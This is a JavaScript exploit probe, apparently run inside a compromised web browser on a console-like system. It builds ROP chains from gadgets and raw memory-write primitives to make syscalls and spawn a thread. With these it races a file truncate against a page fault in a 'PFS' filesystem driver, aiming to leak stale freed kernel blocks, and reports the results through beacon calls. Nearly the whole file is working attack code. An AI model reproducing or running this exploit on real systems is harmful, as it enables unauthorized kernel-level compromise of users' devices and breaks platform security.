// probe572 — PFS Stage B: fault-vs-truncate race, with timestamp proof.
//
// pfs_setattr frees the block range before storing ip->i_size; a concurrent
// fault during that free loop can resolve a freed block through the stale
// vnp_size.
//
// Trigger: write(outfd, map, 8) -> kernel copyin faults the page via
// pfs_getpages.  Lost race = EFAULT (write -1), no SIGBUS.  Won race =
// write 8 and the stale bytes land in the output file.
//
// Timestamps: T records CLOCK_MONOTONIC before/after ftruncate; the main
// records it just before the faulting write.  `inwin=1` means the write fell
// inside the truncate window, so a successful 0xaa read is the stale block,
// not a pre-truncate valid page.
//
// R0 open A | R1 size | R2-R17 fill 8 MiB (16 KiB chunks)
// R18 open B + mmap | R19 ftruncate B + madvise DONTNEED
// R20 thr_new(truncate @2ms, timestamps); main @2.5ms, timestamp, write(B,map,8)
// R21 sleep 100ms + conditional pread | R22 verdict
const SYS = { open: 5, close: 6, write: 4, pread: 0x1db, ftruncate: 0x1e0,
              mmap: 0x1dd, madvise: 75, nanosleep: 0xf0, clock: 232 };
const PATH = '/user/system/webkit/webbrowser/p6_572';
const PATH2 = '/user/system/webkit/webbrowser/p6_572b';
const LEN = 0x800000;      // 8 MiB
const CHUNK = 0x4000;      // 16 KiB
const NW = LEN / CHUNK;    // 512 writes

let p_path = 0, p_path2 = 0, p_chunk = 0;
let p_ts2 = 0, p_ts1s = 0, p_ts3s = 0, p_tsM = 0, p_rbuf = 0;
let p_tvT0 = 0, p_tvT1 = 0, p_tvM = 0, p_tvM1 = 0;
let p_paramT = 0, p_stackT = 0, p_tlsT = 0, p_ctidT = 0, p_ptidT = 0;
let p_fdA = -1, p_fdB = -1, p_va = 0;
let p_werr = -2, p_rn = -2, p_hex = 'na', p_inwin = -1, p_d0 = 0, p_d1 = 0;

function poc_prepare() {
  p_path = malloc(0x80); p_path2 = malloc(0x80);
  for (let i = 0; i < PATH.length; i++) write8(p_path + i, PATH.charCodeAt(i));
  write8(p_path + PATH.length, 0);
  for (let i = 0; i < PATH2.length; i++) write8(p_path2 + i, PATH2.charCodeAt(i));
  write8(p_path2 + PATH2.length, 0);
  p_chunk = malloc(CHUNK);
  for (let i = 0; i < CHUNK; i++) write8(p_chunk + i, 0xaa);
  p_ts2 = malloc(0x10); p_ts1s = malloc(0x10); p_ts3s = malloc(0x10); p_tsM = malloc(0x10); p_rbuf = malloc(0x20);
  p_tvT0 = malloc(0x10); p_tvT1 = malloc(0x10); p_tvM = malloc(0x10); p_tvM1 = malloc(0x10);
  for (const b of [p_tvT0, p_tvT1, p_tvM, p_tvM1]) for (let i = 0; i < 0x10; i++) write8(b + i, 0);
  p_paramT = malloc(0x68); p_stackT = malloc(0x800);
  p_tlsT = malloc(0x100); p_ctidT = malloc(8); p_ptidT = malloc(8);
  globalThis.POC_ROUNDS = 23;
  globalThis.POC_QUIET = true;
  globalThis.PROBE_OUTPUTS = [];
}
function zeroParam() { for (let i = 0; i < 0x68; i++) write8(p_paramT + i, 0); }
function emit(t, o, id, args) {
  const pair = (g, v) => { write64(o, g); write64(o + 8, v); o += 16; };
  pair(t.pop_rax, id);
  pair(t.pop_rdi, args[0] || 0);
  pair(t.pop_rsi, args[1] || 0);
  pair(t.pop_rdx, args[2] || 0);
  pair(t.pop_rcx, args[3] || 0);
  pair(t.pop_r8, args[4] || 0);
  pair(t.pop_r9, args[5] || 0);
  write64(o, t.syscall_wrapper); o += 8;
  return o;
}
function buildTruncThread(t) {
  const H1 = p_stackT + 0x400;
  let o = H1;
  o = emit(t, o, SYS.nanosleep, [p_ts2, 0]);
  o = emit(t, o, SYS.clock, [4, p_tvT0]);       // CLOCK_MONOTONIC
  o = emit(t, o, SYS.ftruncate, [p_fdA, 0]);
  o = emit(t, o, SYS.clock, [4, p_tvT1]);
  const H2 = o + 16;
  write64(o, t.pop_rsp); write64(o + 8, H2); o += 16;
  // idle loop: nanosleep(1s) forever
  let o2 = H2;
  o2 = emit(t, o2, SYS.nanosleep, [p_ts1s, 0]);
  write64(o2, t.pop_rsp); write64(o2 + 8, H2); o2 += 16;
  zeroParam();
  write64(p_paramT + 0x00, t.pop_rax);
  write64(p_paramT + 0x08, 0);
  write64(p_paramT + 0x10, p_stackT);
  write64(p_paramT + 0x18, 0x400);
  write64(p_paramT + 0x20, p_tlsT);
  write64(p_paramT + 0x28, 0);
  write64(p_paramT + 0x30, p_ctidT);
  write64(p_paramT + 0x38, p_ptidT);
  write32(p_paramT + 0x40, 0);
  write64(p_paramT + 0x48, 0);
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const ER = { address: t.errno_fn, args: [], tag: 'errno' };
  const S = (id, args, tag) => ({ rax: id, address: t.syscall_wrapper, args, tag });
  if (R === 0) return [S(SYS.open, [p_path, 0x202, 0x1a4], 'openA'), ER];
  if (R === 1) {
    if (p_fdA < 0) return [ER];
    return [S(SYS.ftruncate, [p_fdA, LEN], 'sizeA'), ER];
  }
  if (R >= 2 && R <= 17) {
    if (p_fdA < 0) return [ER];
    const per = 32, base = (R - 2) * per;
    const c = [];
    for (let i = 0; i < per && base + i < NW; i++) c.push(S(SYS.write, [p_fdA, p_chunk, CHUNK], 'w' + (base + i)));
    c.push(ER);
    return c;
  }
  if (R === 18) return [S(SYS.open, [p_path2, 0x202, 0x1a4], 'openB'), S(SYS.mmap, [0, LEN, 3, 1, p_fdA, 0], 'mmap'), ER];
  if (R === 19) {
    if (!p_va || p_fdB < 0) return [ER];
    return [S(SYS.ftruncate, [p_fdB, 0], 'sizeB'), S(SYS.madvise, [p_va, LEN, 4], 'dontneed'), ER];
  }
  if (R === 20) {
    if (!p_va || p_fdB < 0) return [ER];
    write64(p_ts2, 0n); write64(p_ts2 + 8, 2000000n);   // 2 ms
    write64(p_tsM, 0n); write64(p_tsM + 8, 2500000n);   // 2.5 ms
    write64(p_ts1s, 0n); write64(p_ts1s + 8, 1000000000n);
    write64(p_ts3s, 0n); write64(p_ts3s + 8, 3000000000n);
    // main delay 2.5 ms uses p_tsM
    buildTruncThread(t);
    write64(p_tvM, 0n); write64(p_tvM + 8, 0n);
    beacon('POC', `PFSB|race fdA=${p_fdA}|fdB=${p_fdB}|va=0x${p_va.toString(16)}`);
    flush_beacons();
    return [
      { address: Number(t.errno_fn) - OFFSETS.lk_errno + 0x1d470, args: [p_paramT, 0x68], tag: 'thrT' },
      S(SYS.nanosleep, [p_tsM, 0], 'sleepM'),
      S(SYS.clock, [4, p_tvM], 'clockM'),
      S(SYS.write, [p_fdB, p_va, 8], 'fault_write'),
      S(SYS.clock, [4, p_tvM1], 'clockM1'),
      ER,
    ];
  }
  if (R === 21) {
    write64(p_rbuf, 0n); write64(p_rbuf + 8, 0n);
    const c = [S(SYS.nanosleep, [p_ts3s, 0], 'wait3s')];
    if (p_werr === 8) c.push(S(SYS.pread, [p_fdB, p_rbuf, 8, 0], 'rd'));
    c.push(ER);
    return c;
  }
  return [ER];
}
function tsp(addr) {
  const b = native_context.stage.backing;
  const s = stage_view.getUint32(addr - b, true) + stage_view.getUint32(addr - b + 4, true) * 4294967296;
  const n = stage_view.getUint32(addr - b + 8, true) + stage_view.getUint32(addr - b + 12, true) * 4294967296;
  return s * 1e9 + n;
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const n = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  if (R === 0) { p_fdA = n(v[1]); return false; }
  if (R === 18) {
    p_fdB = n(v[1]); p_va = n(v[2]);
    beacon('PFSB', `fdA=${p_fdA}|fdB=${p_fdB}|va=0x${p_va.toString(16)}`);
    return false;
  }
  if (R === 20) {
    // getpid, thrT, sleepM, clockM, write, clockM1, errno
    p_werr = n(v[4]);
    try {
      p_inwin = 1; // set below in R21 with all timestamps
    } catch (e) {}
    beacon('PFSB2', `write=${p_werr}`);
    return false;
  }
  if (R === 21) {
    // getpid, wait100, [pread], errno -> pread index depends on p_werr
    p_rn = p_werr === 8 ? n(v[2]) : n(v[1]);
    try {
      const t0 = tsp(p_tvT0), t1 = tsp(p_tvT1), tm = tsp(p_tvM);
      p_d0 = Math.round((tm - t0) / 1000);   // us
      p_d1 = Math.round((t1 - t0) / 1000);   // us
      p_inwin = (tm >= t0 && (t1 === 0 || tm <= t1)) ? 1 : 0;
    } catch (e) { p_inwin = -1; }
    if (p_werr === 8) {
      try { p_hex = hex_bytes(read_memory(p_rbuf, 8, 'rbuf')); } catch (e) { p_hex = 'err'; }
    }
    return false;
  }
  if (R === 22) {
    beacon('PFSB3', `write=${p_werr}|read=${p_rn}|inwin=${p_inwin}|d0=${p_d0}us|d1=${p_d1}us|hex=${p_hex}`);
    return true;
  }
  return false;
}
function poc_finish() {}
